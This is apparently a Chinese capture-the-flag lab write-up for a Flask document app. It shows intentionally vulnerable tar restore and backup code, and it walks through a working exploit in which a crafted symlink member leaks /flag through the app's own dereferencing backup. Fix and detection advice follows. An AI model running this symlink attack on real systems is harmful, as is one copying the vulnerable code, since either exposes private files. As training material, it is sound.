# 24 备份恢复 WriteUp

## 1. 关卡信息

- 系统：Quire Docs
- 栈：Python 3.12 / Flask 3.0.3 / SQLite / tarfile
- 容器端口：18324（宿主机）→ 8000（容器）
- 镜像名：24-backup-restore-web
- flag 环境变量：`PALA_FLAG` / `LAB_FLAG`，入口写入 `/flag`；未注入时拒绝启动

## 2. 环境与启动

```bash
cd upload-labs-next/systems/quire-docs/levels/24-backup-restore
docker compose -f docker/docker-compose.yaml up -d --build
```
依赖：flask==3.0.3、gunicorn==22.0.0 及传递依赖，wheel 离线安装（见排错记录）。
compose 限制：仅绑定 127.0.0.1:18324，mem_limit 512m，cpus 0.5，无特权。

## 3. 业务链路

首页列出文档与备份记录 → 「备份恢复」页可一键打包当前文档为 .tar 下载，也可上传 .tar 恢复 → 恢复的文件注册为文档并出现在首页 → 再次备份时会把全部文档（含恢复来的）打进新归档。

## 4. 相关源码

关键文件：src/app.py。

- api_restore()（约 96–165 行），脆弱点在成员名拼接与符号链接处理：
```python
dest = DATA_DIR / name
dest.parent.mkdir(parents=True, exist_ok=True)
if member.issym() or member.islnk():
    os.symlink(member.linkname, dest)
elif member.isfile():
    ...
```
- api_backup()（约 60–90 行）：
```python
with tarfile.open(dest, "w", dereference=True) as tf:
    for d in docs:
        src = DATA_DIR / d["path"]
        if os.path.lexists(src):
            tf.add(src, arcname=d["path"], recursive=False)
```
- DATA_DIR = /data；恢复时成员名未做归一化校验；符号链接按归档原样落盘；备份以 dereference=True 打包，即跟随链接读取目标内容。

## 5. 根因

一句话：api_restore() 对 tar 成员名未过滤 ".."，并按归档原样创建符号链接，restore 之后 api_backup() 以解引用方式重新打包，把链接目标文件的真实内容写进可下载的备份归档。攻击分两个阶段：先放链接，再由产品自身的备份功能代为读取。

## 6. 复现步骤

1. 启动并确认正常备份可用：
```bash
cd upload-labs-next/systems/quire-docs/levels/24-backup-restore && docker compose -f docker/docker-compose.yaml up -d --build
curl -X POST http://127.0.0.1:18324/api/backup
```
2. 构造只含一个符号链接成员的 tar（docs/leaked.md 指向 /flag）：
```bash
python3 - <<'PY'
import tarfile
with tarfile.open('evil.tar', 'w') as tf:
    i = tarfile.TarInfo(name='docs/leaked.md')
    i.type = tarfile.SYMTYPE
    i.linkname = '/flag'
    tf.addfile(i)
PY
```
3. 上传恢复。服务端按原样创建链接并把该条目登记为文档：
```bash
curl -F 'backup=@evil.tar' http://127.0.0.1:18324/api/restore
docker exec quire-24 stat -c '%F' /data/docs/leaked.md   # symbolic link
```
4. 触发备份并下载。打包解引用链接，/flag 的内容进入归档：
```bash
curl -X POST http://127.0.0.1:18324/api/backup
# 从首页取最新 /download/<id>
python3 - <<'PY'
import tarfile
t = tarfile.open('backup-latest.tar')
print(t.extractfile('docs/leaked.md').read().decode())
# <注入的 flag>
PY
```
5. 交叉验证：docker exec quire-24 cat /flag 与解出的内容一致。

## 7. flag 获取与验证

备份归档中的 docs/leaked.md 即 /flag 的逐字节内容，<注入的 flag>。

### 验证与结果

1. pip 安装失败与 23 关相同：mirrors.0e7.cn SSL 失败，改宿主 pip download 离线 wheel 安装（命令同 23 关 writeup）。
2. JSON 中文转义：同 23 关，app.json.ensure_ascii = False。
3. 负对照设计：若先上传普通 tar 再备份，归档里不含 flag（checks/solve.sh 断言）；悬空的符号链接（指向不存在路径）恢复成功且备份流程不中断（打包时按 OSError 跳过）。
4. 断言比对真实 flag：checks/solve.sh 将归档中解出的内容与容器内 /flag 逐字符比对，防止「利用成功」由测试脚本自带 flag 文本造成假阳性。

## 8. 修复建议

1. api_restore() 成员名归一化：dest.resolve() 后断言仍位于 DATA_DIR 内，越界成员记入 errors。
2. 恢复阶段不创建符号链接（member.issym()/islnk() 一律拒绝），或仅允许链接目标也位于 DATA_DIR 内。
3. api_backup() 不要以 dereference=True 打包；遇到符号链接应跳过并告警。即便攻击者放入链接，也不会被产品功能代为读取。

## 9. 与真实来源的差异声明

本关是教学模拟，机制对应 CyberSpace CTF 2024 Zip Zone / TFCCTF 2025 SLIPPY 一类「归档保留符号链接 + 二次打包解引用」题目（赛事归属见 docs/SOURCE-LEDGER.md，未独立复核），未声称复现特定厂商 CVE。.env 在真实题目里对应应用密钥文件，本关以 /flag 代替。

## 10. 检测与防御视角

- 对归档导入做「链接成员拒绝」的默认策略；确需保留链接时校验链接目标。
- 备份打包默认不解引用，链接成员单独标记。
